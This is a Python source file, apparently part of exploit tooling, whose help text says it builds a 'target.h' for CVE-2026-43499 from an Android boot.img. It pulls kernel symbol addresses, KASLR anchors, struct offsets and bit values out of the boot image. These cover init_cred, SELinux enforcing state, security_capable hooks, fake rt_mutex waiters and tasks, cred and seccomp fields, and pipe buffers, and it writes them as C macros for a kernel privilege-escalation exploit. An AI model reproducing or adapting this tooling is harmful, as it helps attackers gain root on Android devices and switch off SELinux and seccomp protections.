def build_header(
    profile: dict[str, Any],
    kallsyms: KallsymsInfo,
    btf: BTFInfo,
    pselect: dict[str, int],
    target_misc_fops: int,
    target_fops: int,
    ashmem_fops: int,
    ashmem_wrappers: dict[str, int],
    slides: dict[str, int],
    security_capable_head: int,
    tif_bit: int,
    pfa_bit: int,
    pipe_merge_flag: int,
    pipe_stride: int,
) -> str:
    h = TargetHeader()
    base = kallsyms.relative_base

    def symbol(name: str) -> int:
        return kallsyms.one(name)

    def address(name: str, offset: int) -> None:
        h.number(name, base + offset, "ULL")

    h.section("target profile")
    h.number("KIMAGE_TEXT_BASE", base, "ULL")
    for macro, key in (
        ("P0_PAGE_OFFSET", "p0_page_offset"),
        ("P0_PHYS_OFFSET", "p0_phys_offset"),
        ("P0_KERNEL_PHYS_LOAD", "p0_kernel_phys_load"),
    ):
        h.number(macro, profile[key], "ULL")
    h.number("PSELECT_WAITER_WORD_SHIFT", pselect["PSELECT_WAITER_WORD_SHIFT"], decimal=True)
    h.add("TARGET_DEVICE_PATH", c_string_literal(str(profile["target_device_path"])))
    h.number("DIRECT_ROOT_CPU", profile["direct_root_cpu"], "U", decimal=True)

    h.section("kernel image addresses")
    address("ASHMEM_MISC_FOPS", target_misc_fops)
    address("TARGET_FOPS", target_fops)
    address("ASHMEM_FOPS", ashmem_fops)
    for macro, field_name in (
        ("ASHMEM_IOCTL", "unlocked_ioctl"),
        ("ASHMEM_COMPAT_IOCTL", "compat_ioctl"),
        ("ASHMEM_MMAP", "mmap"),
        ("ASHMEM_OPEN", "open"),
        ("ASHMEM_RELEASE", "release"),
        ("ASHMEM_SHOW_FDINFO", "show_fdinfo"),
    ):
        address(macro, ashmem_wrappers[field_name])
    for macro, name in (
        ("CONFIGFS_READ_ITER", "configfs_read_iter"),
        ("CONFIGFS_BIN_WRITE_ITER", "configfs_bin_write_iter"),
        ("COPY_SPLICE_READ", "copy_splice_read"),
        ("NOOP_LLSEEK", "noop_llseek"),
        ("INIT_TASK", "init_task"),
        ("INIT_CRED", "init_cred"),
        ("ENTRY_TASK", "__entry_task"),
        ("PER_CPU_OFFSET", "__per_cpu_offset"),
        ("INIT_UTS_NS", "init_uts_ns"),
        ("EMPTY_ZERO_PAGE", "empty_zero_page"),
        ("ROOT_TASK_GROUP", "root_task_group"),
        ("KMALLOC_CACHES", "kmalloc_caches"),
        ("ANON_PIPE_BUF_OPS", "anon_pipe_buf_ops"),
    ):
        address(macro, symbol(name))
    per_cpu_slot = symbol("__per_cpu_offset") + profile["direct_root_cpu"] * 8
    h.number("DIRECT_PER_CPU_OFFSET_SLOT_OFF", per_cpu_slot, "ULL")
    address("DIRECT_PER_CPU_OFFSET_SLOT", per_cpu_slot)
    address(
        "SELINUX_BLOB_SIZES",
        symbol("selinux_blob_sizes") + btf.field("lsm_blob_sizes", "lbs_cred"),
    )
    address(
        "SELINUX_ENFORCING",
        symbol("selinux_state") + btf.field("selinux_state", "enforcing"),
    )
    address("SECURITY_CAPABLE_HEAD", security_capable_head)

    h.section("KASLR anchors")
    for macro, key in (
        ("SLIDE_NFULNL_LOGGER_IMAGE", "SLIDE_NFULNL_LOGGER_OFF"),
        ("SLIDE_LOGGERS_0_1_IMAGE", "SLIDE_LOGGERS_0_1_OFF"),
        ("SLIDE_RANDOM_BOOT_ID_DATA_IMAGE", "SLIDE_RANDOM_BOOT_ID_DATA_OFF"),
        ("SLIDE_SYSCTL_BOOTID_IMAGE", "SLIDE_SYSCTL_BOOTID_OFF"),
    ):
        address(macro, slides[key])
    address("SLIDE_INIT_TASK_IMAGE", symbol("init_task"))
    address("SLIDE_ROOT_TASK_GROUP_IMAGE", symbol("root_task_group"))

    h.section("waiter and fake task fields")
    waiter_fields = {
        "WAITER_TREE_ENTRY_OFF": btf.field("rt_mutex_waiter", "tree"),
        "WAITER_PI_TREE_ENTRY_OFF": btf.field("rt_mutex_waiter", "pi_tree"),
        "WAITER_TASK_OFF": btf.field("rt_mutex_waiter", "task"),
        "WAITER_LOCK_OFF": btf.field("rt_mutex_waiter", "lock"),
        "WAITER_WAKE_STATE_OFF": btf.field("rt_mutex_waiter", "wake_state"),
        "WAITER_PRIO_OFF": btf.field("rt_mutex_waiter", "tree") + btf.field("rt_waiter_node", "prio"),
        "WAITER_DEADLINE_OFF": btf.field("rt_mutex_waiter", "tree") + btf.field("rt_waiter_node", "deadline"),
        "WAITER_WW_CTX_OFF": btf.field("rt_mutex_waiter", "ww_ctx"),
    }
    for name, value in waiter_fields.items():
        h.number(name, value)
    fake_waiter = {
        "FAKE_WAITER_TREE_PRIO_OFF": waiter_fields["WAITER_PRIO_OFF"],
        "FAKE_WAITER_TREE_DEADLINE_OFF": waiter_fields["WAITER_DEADLINE_OFF"],
        "FAKE_WAITER_PI_TREE_ENTRY_OFF": waiter_fields["WAITER_PI_TREE_ENTRY_OFF"],
        "FAKE_WAITER_PI_TREE_PRIO_OFF": waiter_fields["WAITER_PI_TREE_ENTRY_OFF"] + btf.field("rt_waiter_node", "prio"),
        "FAKE_WAITER_PI_TREE_DEADLINE_OFF": waiter_fields["WAITER_PI_TREE_ENTRY_OFF"] + btf.field("rt_waiter_node", "deadline"),
        "FAKE_WAITER_TASK_OFF": waiter_fields["WAITER_TASK_OFF"],
        "FAKE_WAITER_LOCK_OFF": waiter_fields["WAITER_LOCK_OFF"],
        "FAKE_WAITER_WAKE_STATE_OFF": waiter_fields["WAITER_WAKE_STATE_OFF"],
        "FAKE_WAITER_WW_CTX_OFF": waiter_fields["WAITER_WW_CTX_OFF"],
    }
    for name, value in fake_waiter.items():
        h.number(name, value)
    for macro, field_name in (
        ("FAKE_TASK_USAGE_OFF", "usage"),
        ("FAKE_TASK_PRIO_OFF", "prio"),
        ("FAKE_TASK_NORMAL_PRIO_OFF", "normal_prio"),
        ("FAKE_TASK_TASK_GROUP_OFF", "sched_task_group"),
        ("FAKE_TASK_PI_LOCK_OFF", "pi_lock"),
        ("FAKE_TASK_PI_WAITERS_OFF", "pi_waiters"),
        ("FAKE_TASK_PI_TOP_TASK_OFF", "pi_top_task"),
        ("FAKE_TASK_PI_BLOCKED_ON_OFF", "pi_blocked_on"),
        ("FAKE_TASK_UCLAMP_REQ_OFF", "uclamp_req"),
        ("FAKE_TASK_UCLAMP_OFF", "uclamp"),
    ):
        h.number(macro, btf.field("task_struct", field_name))

    h.section("configfs, task, cred, and seccomp")
    for macro, field_name in (
        ("CFG_PAGE_OFF", "page"),
        ("CFG_NEEDS_READ_FILL_OFF", "needs_read_fill"),
        ("CFG_BIN_BUFFER_OFF", "bin_buffer"),
        ("CFG_BIN_BUFFER_SIZE_OFF", "bin_buffer_size"),
        ("CFG_CB_MAX_SIZE_OFF", "cb_max_size"),
    ):
        h.number(macro, btf.field("configfs_buffer", field_name), decimal=True)
    for macro, field_name in (
        ("TASK_PID_OFF", "pid"),
        ("TASK_TGID_OFF", "tgid"),
        ("TASK_ATOMIC_FLAGS_OFF", "atomic_flags"),
        ("TASK_REAL_CRED_OFF", "real_cred"),
        ("TASK_CRED_OFF", "cred"),
        ("TASK_COMM_OFF", "comm"),
        ("TASK_TASKS_OFF", "tasks"),
        ("TASK_SECCOMP_OFF", "seccomp"),
    ):
        h.number(macro, btf.field("task_struct", field_name))
    h.number("TASK_THREAD_INFO_FLAGS_OFF", btf.nested_field("task_struct", ("thread_info", "flags")))
    for macro, field_name in (
        ("CRED_UID_OFF", "uid"),
        ("CRED_SECUREBITS_OFF", "securebits"),
        ("CRED_CAPS_OFF", "cap_inheritable"),
        ("CRED_SECURITY_OFF", "security"),
    ):
        h.number(macro, btf.field("cred", field_name), decimal=True)
    h.number("SELINUX_CRED_OSID_OFF", btf.field("task_security_struct", "osid"), decimal=True)
    h.number("SELINUX_CRED_SID_OFF", btf.field("task_security_struct", "sid"), decimal=True)
    for macro, field_name in (
        ("SECCOMP_MODE_OFF", "mode"),
        ("SECCOMP_FILTER_COUNT_OFF", "filter_count"),
        ("SECCOMP_FILTER_OFF", "filter"),
    ):
        h.number(macro, btf.field("seccomp", field_name))
    h.number("TIF_SECCOMP_BIT", tif_bit, decimal=True)
    h.number("PFA_NO_NEW_PRIVS_BIT", pfa_bit, decimal=True)

    h.section("page, pipe, and file_operations")
    h.number("STRUCT_PAGE_SIZE", btf.size("page"))
    h.number("STRUCT_PAGE_COMPOUND_HEAD_OFF", btf.field("page", "compound_head"))
    h.number("STRUCT_SLAB_CACHE_OFF", btf.field("slab", "slab_cache"))
    h.number("STRUCT_PAGE_TYPE_OFF", btf.field("page", "page_type"))
    h.number("PIPE_BUF_FLAG_CAN_MERGE", pipe_merge_flag)
    h.number("PIPE_INODE_INFO_SIZE", pipe_stride)
    h.number("PIPE_INODE_INFO_SLOTS_PER_PAGE", 4096 // pipe_stride, decimal=True)
    h.number("PIPE_TMP_PAGE_OFF", btf.field("pipe_inode_info", "tmp_page"))
    for macro, field_name in (
        ("FOPS_OWNER_OFF", "owner"),
        ("FOPS_LLSEEK_OFF", "llseek"),
        ("FOPS_READ_OFF", "read"),
        ("FOPS_WRITE_OFF", "write"),
        ("FOPS_READ_ITER_OFF", "read_iter"),
        ("FOPS_WRITE_ITER_OFF", "write_iter"),
        ("FOPS_IOCTL_OFF", "unlocked_ioctl"),
        ("FOPS_COMPAT_IOCTL_OFF", "compat_ioctl"),
        ("FOPS_MMAP_OFF", "mmap"),
        ("FOPS_OPEN_OFF", "open"),
        ("FOPS_RELEASE_OFF", "release"),
        ("FOPS_SPLICE_READ_OFF", "splice_read"),
        ("FOPS_SHOW_FDINFO_OFF", "show_fdinfo"),
    ):
        h.number(macro, btf.field("file_operations", field_name))
    return h.render()


def write_target(path: Path, header: str) -> None:
    path = path.resolve()
    path.parent.mkdir(parents=True, exist_ok=True)
    if path.parent.is_symlink() or not path.parent.is_dir():
        fail("--output 的父目录不是普通目录")
    if path.exists() and (path.is_symlink() or not path.is_file()):
        fail("--output 已存在且不是普通文件")
    fd, temporary = tempfile.mkstemp(prefix=f".{path.name}.", dir=path.parent)
    try:
        with os.fdopen(fd, "w", encoding="utf-8") as stream:
            stream.write(header)
            stream.flush()
            os.fsync(stream.fileno())
        os.replace(temporary, path)
    except Exception:
        try:
            os.unlink(temporary)
        except FileNotFoundError:
            pass
        raise


def make_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description="从 Android boot.img 生成 CVE-2026-43499 的精简 target.h",
    )
    parser.add_argument("--boot", type=Path, required=True, help="Android boot.img")
    parser.add_argument("--profile", type=Path, required=True, help="四字段 profile JSON")
    parser.add_argument("-o", dest="output", type=Path, required=True, help="输出 target.h")
    parser.add_argument("--llvm-objdump", default="llvm-objdump", help="llvm-objdump 命令")
    return parser


def main(argv: list[str] | None = None) -> int:
    args = make_parser().parse_args(argv)
    try:
        if not args.boot.is_file() or args.boot.is_symlink():
            fail("--boot 必须是普通文件，拒绝符号链接")
        if args.output.resolve() == args.boot.resolve():
            fail("--output 不得覆盖 boot.img")

        boot = extract_boot_kernel(args.boot)
        _, config, _ = extract_ikconfig(boot.kernel)
        kallsyms = recover_kallsyms(boot.kernel, boot.kernel_size, boot.image_size)
        btf = locate_btf(boot.kernel, kallsyms)
        validate_btf_consumer_layout(btf)
        profile = complete_profile(load_profile(args.profile), config, boot.image_size)

        btf.validate_percpu_entry_task(
            kallsyms.one("__per_cpu_start"), kallsyms.one("__entry_task")
        )
        with tempfile.TemporaryDirectory(prefix="target-analysis-") as temporary:
            kernel_path = Path(temporary) / "kernel.bin"
            kernel_path.write_bytes(boot.kernel)
            pselect, _ = derive_pselect_layout(
                args.llvm_objdump,
                kernel_path,
                kallsyms,
                btf,
                PSELECT_ROUTE_NFDS,
            )
            seccomp = disassemble_symbol(
                args.llvm_objdump, kernel_path, kallsyms, "seccomp_assign_mode", 0x200
            )
            prctl = disassemble_symbol(
                args.llvm_objdump, kernel_path, kallsyms, "__arm64_sys_prctl", 0x4000
            )
            pipe_write = disassemble_symbol(
                args.llvm_objdump, kernel_path, kallsyms, "pipe_write", 0x1000
            )
            alloc_pipe = disassemble_symbol(
                args.llvm_objdump, kernel_path, kallsyms, "alloc_pipe_info", 0x1000
            )
            tif_bit = derive_tif_seccomp_bit(
                seccomp, btf.field("task_struct", "seccomp")
            )
            pfa_bit = derive_pfa_no_new_privs_bit(
                prctl, btf.field("task_struct", "atomic_flags")
            )
            pipe_merge_flag = derive_pipe_merge_flag(
                pipe_write, btf.field("pipe_buffer", "flags"), btf.size("pipe_buffer")
            )
            pipe_stride, _ = derive_kmalloc_pipe_stride(
                boot.kernel, kallsyms, btf, alloc_pipe
            )
            logger_registration, _ = derive_nf_logger_registration(
                args.llvm_objdump, kernel_path, boot.kernel, kallsyms, btf
            )

        ashmem_fops, ashmem_wrappers = locate_ashmem_fops(boot.kernel, kallsyms, btf)
        target_misc_fops, target_fops, misc_name, fops_name = derive_target_device_fops(
            boot.kernel, kallsyms, btf, profile["target_device_path"]
        )
        slides = locate_slide_objects(boot.kernel, kallsyms, btf, logger_registration)
        security_capable_head = derive_security_capable_head(
            boot.kernel, kallsyms, btf
        )
        header = build_header(
            profile,
            kallsyms,
            btf,
            pselect,
            target_misc_fops,
            target_fops,
            ashmem_fops,
            ashmem_wrappers,
            slides,
            security_capable_head,
            tif_bit,
            pfa_bit,
            pipe_merge_flag,
            pipe_stride,
        )
        write_target(args.output, header)
        macro_count = len(re.findall(r"^#define ", header, re.M)) - 1
        print(f"生成成功: {args.output.resolve()}")
        print(f"kernel SHA-256: {boot.kernel_sha256}")
        print(f"target symbols: {misc_name}, {fops_name}")
        print(f"target macros: {macro_count}")
        return 0
    except GenerationError as exc:
        if os.environ.get("TARGET_GENERATOR_TRACEBACK") == "1":
            raise
        print(f"生成失败: {exc}", file=sys.stderr)
        return 2


if __name__ == "__main__":
    raise SystemExit(main())
